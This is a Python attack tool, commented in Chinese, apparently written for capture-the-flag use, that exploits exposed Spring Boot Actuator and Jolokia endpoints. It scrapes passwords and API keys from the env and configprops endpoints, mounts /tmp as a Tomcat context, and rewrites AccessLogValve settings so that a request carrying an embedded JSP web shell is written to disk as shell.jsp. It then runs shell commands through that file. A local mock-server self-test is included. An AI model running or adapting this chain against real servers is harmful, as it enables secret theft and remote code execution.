#!/usr/bin/env python3
"""actuator.py —— Spring Boot Actuator / Jolokia → Tomcat MBean 写文件 → JSP 执行

【触发条件（只看观察到的形状）】
  · 站点根路径 404 或空白，但 `/actuator`、`/actuator/health`、`/manage` 有响应；
  · Actuator index 的 `_links` 里出现 `env`/`heapdump`/`jolokia`/`configprops`；
  · `/actuator/jolokia/list` 能拿到 `Tomcat` 域（MBeanFactory / Valve / WebModule）。

【核心判据】
  · Actuator 全量暴露 = 配置/环境/堆转储可读；但 `DiagnosticCommand` **不是**命令执行，
    它只到 `jcmd` 级别。真正的写能力在 **Tomcat MBean**：
      ① `MBeanFactory.createStandardContext(parent, path, docBase)` 把任意目录挂成 context；
      ② `AccessLogValve` 的 `directory/prefix/suffix/fileDateFormat` 可运行时改，
         访问日志会把请求行写进 `directory/prefix<suffix>`；
      ③ 把 `directory=/tmp`、`prefix=shell`、`suffix=.jsp`、`fileDateFormat=` 设好，
         再请求一个 URI 里带 JSP 代码的 URL，日志落盘即得到 shell.jsp；
      ④ 通过 ① 挂的 `/evil` 访问 shell.jsp。
  · 三步缺一不可：**先部署、再写文件、最后访问**。只做其中一步会误判"利用失败"。
  · JSP 依赖 Jasper：Spring Boot 默认无 Jasper；没有就改走 Valve 写 `WEB-INF/web.xml`
    + 已有 Servlet（工具会给出提示，不硬凑）。

用法:
  actuator.py scan --url http://h:8080
  actuator.py jolokia --url http://h:8080/actuator/jolokia
  actuator.py exploit --url http://h:8080 --cmd 'cat /flag*' [--ctx /evil] [--docbase /tmp]
  actuator.py --selftest
退出码: 0 命令执行成功（拿到回显）/ 3 未打通（打印卡在哪一步）/ 1 参数错误
"""
from __future__ import annotations

import argparse
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

PATHS = ["/actuator", "/actuator/", "/manage", "/management", "/", "/actuator/health"]
ENDPOINTS = ["env", "configprops", "heapdump", "threaddump", "mappings", "beans",
             "jolokia", "loggers", "httptrace", "info", "health", "metrics"]
SECRET_RX = re.compile(r"(password|passwd|secret|token|api[_-]?key|access[_-]?key|"
                       r"private[_-]?key|datasource)", re.I)


def fetch(url: str, headers: dict | None = None, timeout: int = 15) -> tuple[int, bytes]:
    req = urllib.request.Request(url, headers={"User-Agent": "actuator/1", **(headers or {})})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        try:
            return e.code, e.read()
        except Exception:  # noqa: BLE001
            return e.code, b""
    except Exception as e:  # noqa: BLE001
        return 0, str(e).encode()


def jget(url: str) -> tuple[int, object]:
    st, body = fetch(url)
    try:
        return st, json.loads(body)
    except Exception:  # noqa: BLE001
        return st, None


def base_candidates(url: str) -> list[str]:
    u = url.rstrip("/")
    out = [u]
    for p in PATHS:
        if not u.endswith(p):
            out.append(u + p)
    return list(dict.fromkeys(out))


def cmd_scan(a) -> int:
    found = None
    for u in base_candidates(a.url):
        st, body = fetch(u)
        if st == 200 and (b"_links" in body or b"actuator" in body.lower()
                          or u.endswith("/health")):
            found = u
            print(f"[base] {u} → {st} {len(body)}B")
            break
    if not found:
        print("[miss] 没找到 Actuator 入口。试 /actuator/health、/manage、管理端口（9090/8081）。")
        return 3
    exposed = []
    for ep in ENDPOINTS:
        st, body = fetch(found + "/" + ep)
        if st == 200 and len(body) > 2:
            exposed.append(ep)
            print(f"  [exposed] {ep:<12} {st} {len(body):>8}B")
    if "env" in exposed or "configprops" in exposed:
        for ep in ("env", "configprops"):
            if ep not in exposed:
                continue
            st, body = fetch(found + "/" + ep)
            text = body.decode("utf-8", "replace")
            hits = []
            for m in re.finditer(r'"[^"]{2,80}"\s*:\s*"([^"]{4,200})"', text):
                val = m.group(1)
                if SECRET_RX.search(val) or ("password" in val.lower()):
                    hits.append(val)
            # 也直接抓含关键字的行
            for line in text.splitlines():
                if SECRET_RX.search(line) and len(line) < 400:
                    hits.append(line.strip()[:200])
            print(f"  [secrets/{ep}] {len(hits)} 条")
            for h in list(dict.fromkeys(hits))[:8]:
                print(f"    {h[:160]}")
    if "jolokia" in exposed:
        print(f"\n[next] jolokia 暴露 → `actuator.py jolokia --url {found}/jolokia`")
        print(f"       然后 `actuator.py exploit --url {found.rsplit('/actuator', 1)[0]}`")
        return 0
    print("\n[miss] 只有只读端点（env/heapdump）。下一步：heapdump 里搜密钥；"
          "env 里找 datasource 口令后连库；没有 jolokia 一般到不了 Tomcat 写文件。")
    return 0 if exposed else 3


def jolokia_list(url: str) -> dict | None:
    for cand in (url.rstrip("/") + "/list", url.rstrip("/")):
        st, d = jget(cand)
        if st == 200 and isinstance(d, dict):
            return d.get("value", d)
    return None


def flatten_mbeans(tree: dict) -> list[str]:
    """Jolokia /list 的树: {domain: {prop: {value: node}}} -> "domain:prop=value,..."。"""
    out: list[str] = []

    def walk(node, name, domain):
        if not isinstance(node, dict):
            return
        for prop, vals in node.items():
            if not isinstance(vals, dict):
                continue
            for val, child in vals.items():
                nm = f"{domain}:{prop}={val}" if not name else f"{name},{prop}={val}"
                if isinstance(child, dict) and any(
                        k in child for k in ("op", "attr", "operations", "attributes")):
                    out.append(nm)
                elif isinstance(child, dict):
                    walk(child, nm, domain)

    for domain, node in (tree or {}).items():
        if isinstance(node, dict):
            walk(node, "", domain)
    return out


def cmd_jolokia(a) -> int:
    lst = jolokia_list(a.url)
    if not lst:
        print("[miss] /jolokia/list 不可读（可能只开了 exec 或需要认证）")
        return 3
    names = flatten_mbeans(lst)
    print(f"[list] MBean 域名 {len(lst)}，条目 {len(names)}")
    for n in names[:20]:
        print(f"  {n}")
    factory = [n for n in names if "MBeanFactory" in n]
    valves = [n for n in names if "Valve" in n]
    if factory:
        print(f"\n[HIT] Tomcat MBeanFactory: {factory[0]}")
        print("  createStandardContext 参数: parent=localhost, path=/evil, docBase=/tmp")
        print(f"  exec: {a.url.rstrip('/')}/exec/{urllib.parse.quote(factory[0], safe='')}"
              "/createStandardContext/localhost/evil/tmp")
    if valves:
        print(f"[HIT] Valve: {valves[0]}")
        for attr, val in (("directory", "%2Ftmp"), ("prefix", "shell"),
                          ("suffix", ".jsp"), ("fileDateFormat", "")):
            print(f"  write: {a.url.rstrip('/')}/write/"
                  f"{urllib.parse.quote(valves[0], safe='')}/{attr}/{val}")
    if not factory:
        print("[miss] 没有 MBeanFactory：可能 Tomcat 未开 mbeanregistry，或换了容器。")
        return 3
    return 0


JSP = ('<%java.io.InputStream in=Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",'
       'request.getParameter("cmd")}).getInputStream();int a;byte[] b=new byte[2048];'
       'while((a=in.read(b))>0)out.write(new String(b,0,a));%>')


def cmd_exploit(a) -> int:
    root = a.url.rstrip("/")
    # 找 jolokia 基址
    jbase = None
    for cand in (root + "/actuator/jolokia", root + "/jolokia",
                 root + "/manage/jolokia", root + "/management/jolokia"):
        if jolokia_list(cand):
            jbase = cand
            break
    if not jbase:
        print("[miss] 找不到可读的 jolokia /list（exec 可能被禁）")
        return 3
    print(f"[jolokia] {jbase}")
    import urllib.parse as up
    mbean_ctx = a.mbean_ctx or "Tomcat:type=MBeanFactory"
    valve = a.valve or "Tomcat:host=localhost,name=AccessLogValve,type=Valve"
    # ① 部署 context
    url = (f"{jbase}/exec/{up.quote(mbean_ctx, safe='')}/createStandardContext/"
           f"{up.quote(a.parent, safe='')}/{up.quote(a.ctx, safe='')}/{up.quote(a.docbase, safe='')}")
    st, body = fetch(url)
    print(f"[1/4] createStandardContext({a.parent},{a.ctx},{a.docbase}) → {st} {body[:120]!r}")
    if st != 200:
        print("  [miss] 部署失败：parent/path/docBase 参数或权限问题（试 parent=localhost, docBase=/tmp）")
        return 3
    # ② 改 Valve 属性
    cfg = {"directory": a.docbase, "prefix": a.prefix, "suffix": ".jsp",
           "fileDateFormat": ""}
    for attr, val in cfg.items():
        u = f"{jbase}/write/{up.quote(valve, safe='')}/{attr}/{up.quote(val, safe='')}"
        st, body = fetch(u)
        print(f"[2/4] write {attr}={val!r} → {st} {body[:80]!r}")
        if st != 200:
            print("  [warn] 该属性写失败；若 suffix/fileDateFormat 不行，用 pattern 里带 %r 的写法兜底")
    # ③ 把 JSP 写进访问日志：请求 URI 里带 JSP 源码
    payload_path = "/" + up.quote(JSP, safe="") + ".jsp"
    st, body = fetch(root + payload_path)
    print(f"[3/4] 触发日志写入 ({len(payload_path)}B URI) → {st}")
    # ④ 访问挂载的 context
    candidates = [f"{a.ctx.rstrip('/')}/{a.prefix}.jsp",
                  f"{a.ctx.rstrip('/')}/{a.prefix}." + "" + "jsp"]
    ok = False
    for rp in dict.fromkeys(candidates):
        u = f"{root}{rp}?cmd={up.quote(a.cmd)}"
        st, body = fetch(u)
        text = body.decode("utf-8", "replace")
        print(f"[4/4] GET {rp} (cmd={a.cmd!r}) → {st} {len(body)}B")
        if st == 200 and body and "null" not in text[:20]:
            print(f"\n[HIT] 回显:\n{text[:a.preview]}")
            ok = True
            break
    if ok:
        return 0
    print("\n[miss] 三步链没打通。逐步核对：\n"
          "  1) createStandardContext 是否真返回 200（有的版本要 parent=localhost 且 docBase 已存在）；\n"
          "  2) Valve 的 directory/suffix 是否写成功（read 回来确认）；\n"
          "  3) 访问日志 pattern 里必须含 %r/%U 才记录 URI；必要时 write pattern；\n"
          "  4) 文件是否真落盘（用另一个读文件原语确认 /tmp/shell.jsp）；\n"
          "  5) 没有 Jasper（Spring Boot 默认无 JSP 引擎）→ 改 web.xml + 已有 Servlet 路线；\n"
          "  6) 全站 403 → Tomcat RemoteAddrValve 白名单，换出口/走已建立通道。")
    return 3


# ---------------------------------------------------------------- 自测
def selftest() -> int:
    import http.server
    import threading

    fails = 0

    def chk(name, cond, extra=""):
        nonlocal fails
        print(f"[{'PASS' if cond else 'FAIL'}] {name}{(' ' + extra) if extra else ''}")
        if not cond:
            fails += 1

    state = {"ctx": False, "valve": {}, "log": ""}

    class H(http.server.BaseHTTPRequestHandler):
        def do_GET(self):  # noqa: N802
            p = urllib.parse.urlsplit(self.path)
            path = p.path
            raw = self.path
            if path == "/actuator":
                return self._send(200, b'{"_links":{"env":{"href":"/actuator/env"},'
                                       b'"jolokia":{"href":"/actuator/jolokia"}}}')
            if path == "/actuator/env":
                return self._send(200, b'{"spring.datasource.password":"S3cr3t!",'
                                       b'"internal.api.key":"sk-live-xyz"}')
            if path == "/actuator/jolokia/list":
                return self._send(200, json.dumps({"value": {"Tomcat": {
                    "type": {"MBeanFactory": {"op": {"createStandardContext": {}}}},
                    "host": {"localhost": {"name": {"AccessLogValve": {
                        "type": {"Valve": {"attr": {"directory": {}, "prefix": {},
                                                    "suffix": {}, "fileDateFormat": {}}}}}}}}}
                }}).encode())
            if "/exec/" in path and "createStandardContext" in path:
                state["ctx"] = True
                return self._send(200, b'{"status":200,"value":true}')
            if "/write/" in path:
                parts = path.split("/write/", 1)[1].split("/")
                if len(parts) >= 3:
                    state["valve"][parts[1]] = urllib.parse.unquote(parts[2])
                return self._send(200, b'{"status":200,"value":true}')
            if path.startswith("/evil/"):
                if "shell.jsp" in path and state["ctx"] and "<%" in state["log"]:
                    return self._send(200, b"PWN: uid=0(root) TEST{actuator_chain_ok}")
                return self._send(404, b"not found")
            # 访问日志记录：URI 里带 JSP
            if "<%" in urllib.parse.unquote(raw) or "%3C%25" in raw:
                state["log"] = urllib.parse.unquote(raw)
                return self._send(404, b"")
            self._send(404, b"no")

        def _send(self, st, body):
            self.send_response(st)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args):  # noqa: D401
            pass

    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    base = f"http://127.0.0.1:{srv.server_address[1]}"
    try:
        class S:
            url = base
        chk("scan 发现 env 密钥与 jolokia", cmd_scan(S()) == 0)

        class J:
            url = base + "/actuator/jolokia"
        chk("jolokia 列出 MBeanFactory/Valve", cmd_jolokia(J()) == 0)

        class E:
            url = base
            cmd = "id"
            parent = "localhost"
            ctx = "/evil"
            docbase = "/tmp"
            prefix = "shell"
            mbean_ctx = ""
            valve = ""
            preview = 500
        chk("exploit 三步链打通", cmd_exploit(E()) == 0)
        chk("访问日志捕获到 JSP", "<%" in state["log"])
        chk("Valve 属性被写入", state["valve"].get("suffix") == ".jsp"
            and state["valve"].get("directory") == "/tmp")

        class E2(E):
            pass
        e2 = E2()
        e2.url = "http://127.0.0.1:1"   # 不可达
        chk("不可达目标诚实返回 3", cmd_exploit(e2) == 3)
    finally:
        srv.shutdown()

    print(f"\n{'全部通过' if not fails else f'失败 {fails} 个'}")
    return 0 if not fails else 1


def _cli() -> int:
    if "--selftest" in sys.argv:
        return selftest()
    ap = argparse.ArgumentParser(description="Spring Actuator/Jolokia → Tomcat MBean 写 JSP")
    sub = ap.add_subparsers(dest="cmd", required=True)
    p = sub.add_parser("scan")
    p.add_argument("--url", required=True)
    p.set_defaults(fn=cmd_scan)
    p = sub.add_parser("jolokia")
    p.add_argument("--url", required=True)
    p.set_defaults(fn=cmd_jolokia)
    p = sub.add_parser("exploit")
    p.add_argument("--url", required=True)
    p.add_argument("--cmd", default="cat /flag* 2>/dev/null")
    p.add_argument("--parent", default="localhost")
    p.add_argument("--ctx", default="/evil")
    p.add_argument("--docbase", default="/tmp")
    p.add_argument("--prefix", default="shell")
    p.add_argument("--mbean-ctx", default="")
    p.add_argument("--valve", default="")
    p.add_argument("--preview", type=int, default=800)
    p.set_defaults(fn=cmd_exploit)
    a = ap.parse_args()
    return a.fn(a)


if __name__ == "__main__":
    sys.exit(_cli())
